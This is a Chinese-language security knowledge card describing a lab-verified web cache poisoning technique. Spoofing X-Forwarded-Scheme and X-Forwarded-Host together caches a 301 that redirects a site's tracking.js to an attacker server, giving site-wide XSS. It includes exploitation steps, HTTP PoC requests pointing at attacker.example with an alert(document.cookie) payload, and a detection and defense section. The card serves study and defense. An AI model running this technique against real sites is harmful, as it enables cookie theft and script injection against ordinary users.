---
id: web-generic-cache-poisoning-multi-header-scheme-host-redirect-js
title: X-Forwarded-Scheme + X-Forwarded-Host 组合缓存投毒：诱导 301 到攻击者域，再缓存被投毒的 /resources/js/tracking.js 实现全站 XSS
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: web-cache-poisoning-multi-header-redirect-static-js
aliases:
- 多标头缓存投毒
- X-Forwarded-Scheme 缓存投毒
- 重定向缓存投毒
- tracking.js 投毒
- 静态资源缓存投毒
tags:
- web
- cache-poisoning
- unkeyed-header
- x-forwarded-scheme
- x-forwarded-host
- open-redirect
- static-asset
- xss
- cdn
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V818
  verified_at: '2026-11-15T14:19:35+08:00'
  notes: 已对照原文 2.3 与图片核对：仅 XFH 不跳转、仅 X-Forwarded-Scheme 跳回原站、两者同加得 301 Location https://test.com/...（X-Cache miss 后 hit），转而对 /resources/js/tracking.js 用 XFS+XFH 投毒 301、exploit server Craft response 提供 application/javascript 的 alert(document.cookie)，访问主页触发；Param Miner origin 噪点说明一致。已修正卡内『116 实验室提示』这一无来源表述为『Param Miner 的 origin 噪点』（staging 与 knowledge 同步）。dedup 与 smuggling-redirect 等均 related/new，dup-scan 无 pair。
---

## 一句话结论

当应用同时信任 `X-Forwarded-Scheme` 与 `X-Forwarded-Host` 时，单独伪造任一标头都无效，但两者同时伪造会使源站返回 `301 Location: https://<X-Forwarded-Host>/<path>`；攻击者把 XFH 指向自控服务器，对主页引用的静态 JS（`/resources/js/tracking.js`）发起该请求使 301 被缓存，之后用户访问主页加载 tracking.js 时被重定向到攻击者服务器执行恶意 JS，形成缓存投毒 XSS。

## 原理

- **两个非缓存键缺一不可**：应用逻辑大致为「如果 `X-Forwarded-Scheme` 不是 https，则用 `X-Forwarded-Host` 拼出 `https://<host><path>` 并 301 跳转」。只加 XFH 时协议仍是原协议，不触发跳转；只加 X-Forwarded-Scheme 时主机仍取原 Host，跳转到原站；两者同时伪造才产生指向攻击者域名的 301。
- **为什么投毒静态 JS 而不是主页**：主页 HTML 本身是静态内容，直接投毒主页要缓存一个含攻击者脚本的 HTML 响应，而多数缓存对 301 之类的重定向响应更容易缓存（且 `Location` 依赖非缓存键）。主页固定引用 `/resources/js/tracking.js`，只要该 JS 请求的缓存响应变成 301，受害者加载主页时脚本请求就会被导向攻击者服务器。
- **攻击者服务器配合**：在自控服务器上为该路径返回 `Content-Type: application/javascript` 与 `alert(document.cookie)`（或任意 XSS 载荷）。缓存只保存 301 本身，实际 JS 内容由攻击者服务器实时返回，便于随时改载荷。
- **命中验证**：探测时看 `X-Cache: miss`，再次请求同一 URL 应返回 `X-Cache: hit` 且仍是 301，说明重定向已被缓存；之后无特殊标头的普通用户请求也会拿到该 301。
- **Param Miner 的 origin 噪点**：Param Miner 的头爆破一般都会报 `origin` 头（`https://%s.%h`），原文建议暂时忽略，聚焦真正影响响应的 `x-forwarded-scheme`/`x-forwarded-host`。

## 触发条件

- 目标前方有缓存层且对 3xx 响应也会缓存。
- 应用同时使用 `X-Forwarded-Scheme`（决定是否强制 https）与 `X-Forwarded-Host`（拼接跳转主机），且两者均不在缓存键中。
- 页面引用某个可被单独请求并缓存的静态资源（JS/CSS），受害者会周期性访问引用它的公共页面。
- 攻击者拥有可对外提供 JS 的服务器（HTTP/HTTPS 均可，取决于 Location 协议）。

## 利用步骤

1. Param Miner 猜头，确认 `X-Forwarded-Scheme` 与 `X-Forwarded-Host` 会影响响应。
2. 手工验证：仅加 XFH 或仅加 X-Forwarded-Scheme 均不跳转；两者同时加且 XFH 指向外部域名时返回 301。
3. 在攻击者服务器准备 `/resources/js/tracking.js`，响应头 `Content-Type: application/javascript`，Body 为 `alert(document.cookie)`（实验室用 Craft response 功能配置 File/Head/Body）。
4. 对 `GET /resources/js/tracking.js` 发起带 `X-Forwarded-Scheme: <任意非 https 值>` 与 `X-Forwarded-Host: <攻击者服务器>` 的请求，使 301 进入该 URL 的缓存（先看 miss，再请求看 hit）。
5. 访问主页 `/`，页面加载的 tracking.js 命中缓存的 301，被重定向到攻击者服务器执行 JS，XSS 触发。

## PoC

```http
# 投毒静态 JS 的缓存：两个非缓存键同时伪造
GET /resources/js/tracking.js HTTP/1.1
Host: target.com
X-Forwarded-Scheme: test.com
X-Forwarded-Host: attacker.example

# 响应：
HTTP/1.1 301 Found
Location: https://attacker.example/resources/js/tracking.js
Cache-Control: max-age=30
X-Cache: miss
```

```http
# 攻击者服务器对 /resources/js/tracking.js 的响应
HTTP/1.1 200 OK
Content-Type: application/javascript; charset=utf-8

alert(document.cookie)
```

## 变体与关联

- 同族非缓存键投毒（单标头/未键 Cookie/未键查询串）见 [[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]；查询串与参数隐藏版本见 [[web-generic-cache-poisoning-unkeyed-query-parameter-cloaking]]。
- 请求走私把带攻击者 Host 的 301 藏进后端请求、前端按下一请求 URL 缓存的版本见 [[web-generic-cache-poisoning-smuggling-redirect-static-asset]]，区别是本卡不需要走私，直接利用非缓存键的 301。
- 开放重定向类问题与 Host/XFH 校验缺失相关，可参考 [[web-generic-host-header-validation-bypass-ambiguity]]。

## 检测与防御

- 缓存层：将 XFH/X-Forwarded-Scheme 纳入缓存键；对 3xx 响应携带外部 Location 的不缓存或缩短 TTL。
- 应用层：不信任代理头；跳转目标使用固定白名单域名而非请求头；对 XFH 做严格校验。
- 检测：缓存中出现带外部域名的 301；短时间内对静态资源 URL 出现带 `X-Forwarded-*` 的探测请求，随后普通用户请求该资源返回 301。
